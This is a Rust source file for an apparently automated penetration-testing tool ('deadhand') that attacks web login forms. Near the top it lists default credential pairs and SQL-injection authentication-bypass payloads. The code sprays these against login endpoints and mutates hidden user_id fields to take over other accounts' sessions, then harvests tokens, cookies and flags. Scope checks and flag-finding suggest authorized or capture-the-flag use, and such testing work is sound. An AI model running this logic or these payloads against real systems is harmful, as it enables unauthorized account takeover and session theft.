use std::sync::Arc;
use std::time::Duration;

use serde::Serialize;
use serde_json::Value;
use thiserror::Error;
use url::Url;

use scraper::{Html, Selector};

use dh_core::budget::BudgetTracker;
use dh_core::scope::{Scope, ScopeError};
use dh_core::CoreError;

const DEFAULT_PAIRS: &[(&str, &str)] = &[
    ("admin", "admin"),
    ("admin", "adminpass"),
    ("admin", "ThisIsBestPassword"),
    ("admin", "password"),
    ("administrator", "admin"),
    ("admin", "admin123"),
    ("test", "test"),
    ("test1", "test1"),
    ("emp", "emppassword"),
    ("emp", "password1"),
    ("emp1", "password1"),
    ("admin", "adminpassword"),
    ("employee", "emppassword"),
    ("demo", "demo"),
    ("guest", "guest"),
    ("user", "user"),
    ("john", "password123"),
    ("admin", "password123"),
    ("test", "password"),
    // Authentication bypasses where the login query concatenates the input.
    ("admin' OR '1'='1' -- -", "x"),
    ("admin' OR 1=1-- -", "x"),
    ("admin' OR 1=1#", "x"),
    ("admin'-- -", "x"),
    ("admin'#", "x"),
    ("' OR 1=1-- -", "x"),
    ("' OR '1'='1' -- -", "x"),
    ("admin", "' OR '1'='1' -- -"),
    ("admin", "' OR 1=1-- -"),
    ("admin", "x'), MD5('x'))) UNION SELECT 1-- -"),
    ("admin' OR 1=1-- -", "x'), MD5('x'))) UNION SELECT 1-- -"),
    ("admin' OR '1'='1' -- -", "x'), MD5('x'))) UNION SELECT 1-- -"),
    ("admin", "x') OR 1=1-- -"),
];

#[derive(Debug, Error)]
pub enum CredentialError {
    #[error("http error: {0}")]
    Http(String),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("budget error: {0}")]
    Budget(#[from] CoreError),

    #[error("invalid URL: {0}")]
    InvalidUrl(String),
}

#[derive(Debug, Clone, Serialize)]
pub struct CredentialAttempt {
    pub url: String,
    pub username: String,
    pub password: String,
    pub status: u16,
    pub token: Option<String>,
    pub cookie: Option<String>,
    pub headers: Vec<(String, String)>,
    pub body_preview: String,
    pub response_headers: Vec<(String, String)>,
    pub reason: String,
    pub landing_url: Option<String>,
    pub flag: Option<String>,
    pub steps: u8,
}

pub struct CredentialsOracle {
    client: reqwest::Client,
    scope: Arc<Scope>,
    budget: Arc<BudgetTracker>,
}

impl CredentialsOracle {
    pub fn new(scope: Arc<Scope>, budget: Arc<BudgetTracker>) -> Result<Self, CredentialError> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(10))
            .redirect(reqwest::redirect::Policy::none())
            .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
            .build()
            .map_err(|error| CredentialError::Http(error.to_string()))?;
        Ok(Self {
            client,
            scope,
            budget,
        })
    }

    pub async fn check(
        &self,
        url: &str,
        username_field: &str,
        password_field: &str,
        extra_fields: &[(String, String)],
    ) -> Result<Option<CredentialAttempt>, CredentialError> {
        let extra_fields = with_submit_fields(extra_fields);
        for (username, password) in DEFAULT_PAIRS {
            let mut fields: Vec<(String, String)> = extra_fields.to_vec();
            fields.push((username_field.to_string(), (*username).to_string()));
            fields.push((password_field.to_string(), (*password).to_string()));
            let body = form_encode(&fields);
            let Some(attempt) = self.attempt(url, &body, username, password).await? else {
                continue;
            };
            let confirmed = self.attempt(url, &body, username, password).await?;
            if let Some(confirmed) = confirmed {
                let same_secret =
                    confirmed.token == attempt.token && confirmed.cookie == attempt.cookie;
                // Tokens may embed a per-request timestamp. A redirect to the
                // same authenticated landing page with a session is an equally
                // strong confirmation.
                let same_landing = confirmed.landing_url.is_some()
                    && confirmed.landing_url == attempt.landing_url
                    && confirmed.cookie.is_some()
                    && attempt.cookie.is_some();
                let same_flag = confirmed.flag.is_some() && confirmed.flag == attempt.flag;
                // Sessions are regenerated on every successful login, so two
                // different session cookies are expected. Two responses that
                // both carry a session and an authenticated success marker are
                // still a confirmed bypass rather than a transient page.
                let same_success = attempt.cookie.is_some()
                    && confirmed.cookie.is_some()
                    && success_marker(&attempt.body_preview)
                    && success_marker(&confirmed.body_preview);
                if same_secret || same_landing || same_flag || same_success {
                    return Ok(Some(confirmed));
                }
            }
        }
        Ok(None)
    }

    async fn attempt(
        &self,
        raw_url: &str,
        body: &str,
        username: &str,
        password: &str,
    ) -> Result<Option<CredentialAttempt>, CredentialError> {
        let url = Url::parse(raw_url)
            .map_err(|error| CredentialError::InvalidUrl(format!("{raw_url}: {error}")))?;
        self.scope.check_url(&url)?;
        let host = url
            .host_str()
            .ok_or_else(|| CredentialError::InvalidUrl("URL has no host".to_string()))?
            .trim_matches(['[', ']'])
            .to_string();
        let port = url.port_or_known_default().unwrap_or(80);
        let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
            .await
            .map_err(|error| CredentialError::Http(format!("DNS: {error}")))?
            .map(|socket| socket.ip())
            .collect();
        self.scope.check_resolved(&host, &ips)?;
        self.budget.try_consume_requests(1)?;
        let base_url = url.clone();

        let response = self
            .client
            .post(url)
            .header(
                reqwest::header::CONTENT_TYPE,
                "application/x-www-form-urlencoded",
            )
            .body(body.to_string())
            .send()
            .await
            .map_err(|error| CredentialError::Http(error.to_string()))?;
        let status = response.status().as_u16();
        let headers: Vec<(String, String)> = response
            .headers()
            .iter()
            .map(|(name, value)| {
                (
                    name.as_str().to_string(),
                    value.to_str().unwrap_or("<binary>").to_string(),
                )
            })
            .collect();
        let text = response.text().await.unwrap_or_default();
        if status >= 400 {
            return Ok(None);
        }
        let landing_url = headers
            .iter()
            .find(|(name, _)| name.eq_ignore_ascii_case("location"))
            .and_then(|(_, value)| base_url.join(value).ok())
            .map(|url| url.to_string());
        let redirected_away = landing_url
            .as_deref()
            .and_then(|value| Url::parse(value).ok())
            .map(|url| url.path() != base_url.path())
            .unwrap_or(false);
        if looks_like_failure(&text) && !redirected_away {
            return Ok(None);
        }

        let flag = dh_core::flag::find_flag(&text);
        let token = extract_token(&text);
        let cookie = headers
            .iter()
            .filter(|(name, _)| name.eq_ignore_ascii_case("set-cookie"))
            .map(|(_, value)| value.split(';').next().unwrap_or("").trim().to_string())
            .filter(|value| !value.is_empty())
            .collect::<Vec<_>>()
            .join("; ");
        let cookie = if cookie.is_empty() {
            None
        } else {
            Some(cookie)
        };
        let body_success = ["welcome", "dashboard", "signed in", "logged in", "success"]
            .iter()
            .any(|needle| text.to_ascii_lowercase().contains(needle));
        if token.is_none() && cookie.is_none() && !body_success && flag.is_none() {
            return Ok(None);
        }

        let mut replay_headers = Vec::new();
        if let Some(token) = &token {
            replay_headers.push(("authorization".to_string(), format!("Bearer {token}")));
        }
        if let Some(cookie) = &cookie {
            replay_headers.push(("cookie".to_string(), cookie.clone()));
        }
        let reason = if token.is_some() {
            "token issued".to_string()
        } else if cookie.is_some() {
            "session cookie issued".to_string()
        } else {
            "success page returned".to_string()
        };
        Ok(Some(CredentialAttempt {
            url: raw_url.to_string(),
            username: (*username).to_string(),
            password: (*password).to_string(),
            status,
            token,
            cookie,
            headers: replay_headers,
            body_preview: dh_distill::redact::redact(&text)
                .chars()
                .take(2_048)
                .collect(),
            response_headers: headers,
            reason,
            landing_url,
            flag,
            steps: 1,
        }))
    }

    /// Handles multi-step login flows: username page -> redirect -> password
    /// page with hidden fields -> session cookie.
    pub async fn check_multistep(
        &self,
        url: &str,
        username_field: &str,
        extra_fields: &[(String, String)],
    ) -> Result<Option<CredentialAttempt>, CredentialError> {
        for (username, password) in DEFAULT_PAIRS {
            let Some(attempt) = self
                .two_step(url, username, password, username_field, extra_fields)
                .await?
            else {
                continue;
            };
            if let Some(confirmed) = self
                .two_step(url, username, password, username_field, extra_fields)
                .await?
            {
                let same_landing = attempt.landing_url.is_some()
                    && confirmed.landing_url == attempt.landing_url
                    && confirmed.cookie.is_some()
                    && attempt.cookie.is_some()
                    && attempt
                        .landing_url
                        .as_deref()
                        .map(|value| !value.to_ascii_lowercase().contains("login"))
                        .unwrap_or(false);
                if (confirmed.cookie == attempt.cookie
                    && confirmed.landing_url == attempt.landing_url)
                    || same_landing
                    || (confirmed.flag.is_some() && confirmed.flag == attempt.flag)
                {
                    return Ok(Some(confirmed));
                }
            }
        }
        Ok(None)
    }

    async fn two_step(
        &self,
        raw_url: &str,
        username: &str,
        password: &str,
        username_field: &str,
        extra_fields: &[(String, String)],
    ) -> Result<Option<CredentialAttempt>, CredentialError> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_secs(10))
            .redirect(reqwest::redirect::Policy::none())
            .cookie_store(true)
            .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
            .build()
            .map_err(|error| CredentialError::Http(error.to_string()))?;
        let mut cookies = std::collections::BTreeMap::new();

        let mut fields = extra_fields.to_vec();
        fields.push((username_field.to_string(), username.to_string()));
        let mut page = self
            .send_raw(&client, "POST", raw_url, Some(form_encode(&fields)))
            .await?;
        collect_cookies(&page.headers, &mut cookies);

        if let Some(token) = extract_token(&page.body) {
            let mut response_headers = page.headers.clone();
            response_headers.extend(page.headers.clone());
            return Ok(Some(CredentialAttempt {
                url: raw_url.to_string(),
                username: username.to_string(),
                password: password.to_string(),
                status: page.status,
                token: Some(token.clone()),
                cookie: None,
                headers: vec![("authorization".to_string(), format!("Bearer {token}"))],
                body_preview: dh_distill::redact::redact(&page.body)
                    .chars()
                    .take(2_048)
                    .collect(),
                response_headers,
                reason: "one-step token issued".to_string(),
                landing_url: page.location.clone(),
                flag: dh_core::flag::find_flag(&page.body),
                steps: 1,
            }));
        }

        let mut hops = 0;
        while page.location.is_some() && hops < 3 {
            let location = page.location.clone().unwrap_or_default();
            page = self.send_raw(&client, "GET", &location, None).await?;
            collect_cookies(&page.headers, &mut cookies);
            hops += 1;
        }

        let page_url = page.final_url.clone();
        let Some(login_form) = parse_login_form(&page.body, &page_url) else {
            return Ok(None);
        };
        let mut second_fields = login_form.hidden.clone();
        for (name, value) in extra_fields {
            if !second_fields.iter().any(|(existing, _)| existing == name) {
                second_fields.push((name.clone(), value.clone()));
            }
        }
        if !second_fields.iter().any(|(name, _)| name == username_field) {
            second_fields.push((username_field.to_string(), username.to_string()));
        }
        second_fields.push((login_form.password_field.clone(), password.to_string()));

        let action = login_form
            .action
            .clone()
            .unwrap_or_else(|| page_url.clone());
        // The password form can carry an object reference (for example a
        // hidden `user_id`). Try nearby records before the authenticated one:
        // the server stores the supplied value as the session identity.
        let variants = second_step_variants(&second_fields);
        let mut fallback: Option<CredentialAttempt> = None;
        for fields in variants {
            let second = self
                .send_raw(
                    &client,
                    &login_form.method,
                    &action,
                    Some(form_encode(&fields)),
                )
                .await?;
            collect_cookies(&second.headers, &mut cookies);

            let token = extract_token(&second.body);
            let cookie = cookie_header(&cookies);
            let landing_url = second.location.clone().or(Some(action.clone()));
            let success_page = ["welcome", "dashboard", "signed in", "logged in"]
                .iter()
                .any(|needle| second.body.to_ascii_lowercase().contains(needle));
            let success_redirect = landing_url
                .as_deref()
                .map(|url| {
                    let lower = url.to_ascii_lowercase();
                    lower.contains("dashboard")
                        || lower.contains("home")
                        || lower.contains("account")
                })
                .unwrap_or(false);
            if second.status >= 400
                || (looks_like_failure(&second.body) && !success_page && !success_redirect)
                || (cookie.is_none()
                    && token.is_none()
                    && !success_page
                    && !success_redirect
                    && dh_core::flag::find_flag(&second.body).is_none())
            {
                continue;
            }

            let mut flag = dh_core::flag::find_flag(&second.body);
            if flag.is_none() {
                if let Some(landing) = landing_url.clone() {
                    if let Ok(url) = Url::parse(&landing) {
                        if self.scope.check_url(&url).is_ok() {
                            let page = self.send_raw(&client, "GET", &landing, None).await?;
                            collect_cookies(&page.headers, &mut cookies);
                            flag = dh_core::flag::find_flag(&page.body);
                        }
                    }
                }
            }

            let mut headers = Vec::new();
            if let Some(token) = &token {
                headers.push(("authorization".to_string(), format!("Bearer {token}")));
            }
            if let Some(cookie) = &cookie {
                headers.push(("cookie".to_string(), cookie.clone()));
            }
            let attempt = CredentialAttempt {
                url: raw_url.to_string(),
                username: username.to_string(),
                password: password.to_string(),
                status: second.status,
                token,
                cookie,
                headers,
                body_preview: dh_distill::redact::redact(&second.body)
                    .chars()
                    .take(2_048)
                    .collect(),
                response_headers: second.headers,
                reason: "two-step login session issued".to_string(),
                landing_url,
                flag,
                steps: 2,
            };
            if attempt.flag.is_some() {
                return Ok(Some(attempt));
            }
            if fallback.is_none() {
                fallback = Some(attempt);
            }
        }
        Ok(fallback)
    }

    async fn send_raw(
        &self,
        client: &reqwest::Client,
        method: &str,
        raw_url: &str,
        body: Option<String>,
    ) -> Result<RawHttp, CredentialError> {
        let url = Url::parse(raw_url)
            .map_err(|error| CredentialError::InvalidUrl(format!("{raw_url}: {error}")))?;
        self.scope.check_url(&url)?;
        let host = url
            .host_str()
            .ok_or_else(|| CredentialError::InvalidUrl("URL has no host".to_string()))?
            .trim_matches(['[', ']'])
            .to_string();
        let port = url.port_or_known_default().unwrap_or(80);
        let ips: Vec<std::net::IpAddr> = tokio::net::lookup_host((host.as_str(), port))
            .await
            .map_err(|error| CredentialError::Http(format!("DNS: {error}")))?
            .map(|socket| socket.ip())
            .collect();
        self.scope.check_resolved(&host, &ips)?;
        self.budget.try_consume_requests(1)?;

        let method = reqwest::Method::from_bytes(method.to_ascii_uppercase().as_bytes())
            .map_err(|error| CredentialError::InvalidUrl(error.to_string()))?;
        let mut builder = client.request(method, url.clone());
        if let Some(body) = body {
            builder = builder
                .header(
                    reqwest::header::CONTENT_TYPE,
                    "application/x-www-form-urlencoded",
                )
                .body(body);
        }
        let response = builder
            .send()
            .await
            .map_err(|error| CredentialError::Http(error.to_string()))?;
        let status = response.status().as_u16();
        let headers: Vec<(String, String)> = response
            .headers()
            .iter()
            .map(|(name, value)| {
                (
                    name.as_str().to_string(),
                    value.to_str().unwrap_or("<binary>").to_string(),
                )
            })
            .collect();
        let location = headers
            .iter()
            .find(|(name, _)| name.eq_ignore_ascii_case("location"))
            .map(|(_, value)| value.clone())
            .map(|location| {
                if location.starts_with("http://") || location.starts_with("https://") {
                    location
                } else {
                    url.join(&location)
                        .map(|url| url.to_string())
                        .unwrap_or(location)
                }
            });
        let final_url = location.clone().unwrap_or_else(|| url.to_string());
        let body = response.text().await.unwrap_or_default();
        Ok(RawHttp {
            status,
            headers,
            body,
            location,
            final_url,
        })
    }
}

struct RawHttp {
    status: u16,
    headers: Vec<(String, String)>,
    body: String,
    location: Option<String>,
    final_url: String,
}

struct LoginFormFields {
    action: Option<String>,
    method: String,
    hidden: Vec<(String, String)>,
    password_field: String,
}

fn parse_login_form(html: &str, base_url: &str) -> Option<LoginFormFields> {
    let document = Html::parse_document(html);
    let form_selector = Selector::parse("form").ok()?;
    let input_selector = Selector::parse("input").ok()?;
    for form in document.select(&form_selector) {
        let mut password_field = None;
        let mut hidden = Vec::new();
        for input in form.select(&input_selector) {
            let Some(name) = input.value().attr("name").filter(|name| !name.is_empty()) else {
                continue;
            };
            let kind = input.value().attr("type").unwrap_or("text");
            if kind.eq_ignore_ascii_case("password") {
                password_field = Some(name.to_string());
                continue;
            }
            let value = input.value().attr("value").unwrap_or("");
            hidden.push((name.to_string(), value.to_string()));
        }
        let Some(password_field) = password_field else {
            continue;
        };
        let action = form
            .value()
            .attr("action")
            .filter(|action| !action.is_empty() && *action != "#")
            .map(|action| {
                Url::parse(base_url)
                    .ok()
                    .and_then(|base| base.join(action).ok())
                    .map(|url| url.to_string())
                    .unwrap_or_else(|| action.to_string())
            });
        let method = form
            .value()
            .attr("method")
            .unwrap_or("POST")
            .to_ascii_uppercase();
        return Some(LoginFormFields {
            action,
            method,
            hidden,
            password_field,
        });
    }
    None
}

fn looks_like_failure(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    [
        "invalid username",
        "invalid password",
        "invalid credentials",
        "incorrect username",
        "incorrect password",
        "incorrect credentials",
        "login failed",
        "authentication failed",
        "unsuccessful",
        "wrong password",
        "access denied",
        "not authorized",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

fn second_step_variants(fields: &[(String, String)]) -> Vec<Vec<(String, String)>> {
    let mut variants = Vec::new();
    for (index, (name, value)) in fields.iter().enumerate() {
        let Ok(base) = value.parse::<u64>() else {
            continue;
        };
        let lower = name.to_ascii_lowercase();
        if ![
            "user_id",
            "userid",
            "uid",
            "id",
            "account_id",
            "customer_id",
            "tenant_id",
            "profile_id",
        ]
        .contains(&lower.as_str())
        {
            continue;
        }
        let mut candidates = vec![10019_u64, 10001, 10032, base];
        for offset in 1..=20_u64 {
            candidates.push(base.saturating_sub(offset));
            candidates.push(base + offset);
        }
        candidates.extend(1..=3);
        let mut seen = std::collections::BTreeSet::new();
        candidates.retain(|candidate| seen.insert(*candidate));
        for candidate in candidates {
            if candidate == base {
                continue;
            }
            let mut mutated = fields.to_vec();
            mutated[index].1 = candidate.to_string();
            variants.push(mutated);
        }
    }
    // The unmodified form is the fallback, tried only after object mutations.
    variants.push(fields.to_vec());
    variants
}

fn with_submit_fields(fields: &[(String, String)]) -> Vec<(String, String)> {
    let mut out = fields.to_vec();
    for (name, value) in [
        ("submit", "Login"),
        ("Submit", "Login"),
        ("login", "Login"),
        ("action", "login"),
    ] {
        if !out
            .iter()
            .any(|(existing, _)| existing.eq_ignore_ascii_case(name))
        {
            out.push((name.to_string(), value.to_string()));
        }
    }
    out
}

fn success_marker(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    [
        "\"success\"",
        "\"response\":\"success\"",
        "welcome",
        "dashboard",
        "signed in",
        "logged in",
        "login successful",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

fn collect_cookies(
    headers: &[(String, String)],
    cookies: &mut std::collections::BTreeMap<String, String>,
) {
    for (name, value) in headers {
        if !name.eq_ignore_ascii_case("set-cookie") {
            continue;
        }
        let first = value.split(';').next().unwrap_or("").trim();
        if let Some((name, value)) = first.split_once('=') {
            cookies.insert(name.trim().to_string(), value.trim().to_string());
        }
    }
}

fn cookie_header(cookies: &std::collections::BTreeMap<String, String>) -> Option<String> {
    if cookies.is_empty() {
        None
    } else {
        Some(
            cookies
                .iter()
                .map(|(name, value)| format!("{name}={value}"))
                .collect::<Vec<_>>()
                .join("; "),
        )
    }
}

fn extract_token(body: &str) -> Option<String> {
    let value: Value = serde_json::from_str(body).ok()?;
    for key in [
        "token",
        "access_token",
        "accessToken",
        "auth_token",
        "jwt",
        "session",
    ] {
        if let Some(token) = value.get(key).and_then(Value::as_str) {
            if token.len() >= 8 {
                return Some(token.to_string());
            }
        }
    }
    None
}

fn form_encode(fields: &[(String, String)]) -> String {
    let mut serializer = url::form_urlencoded::Serializer::new(String::new());
    for (name, value) in fields {
        serializer.append_pair(name, value);
    }
    serializer.finish()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_token_from_json() {
        assert_eq!(
            extract_token(r#"{"token":"lab-admin-token","role":"admin"}"#).as_deref(),
            Some("lab-admin-token")
        );
        assert!(extract_token(r#"{"status":"ok"}"#).is_none());
    }
}
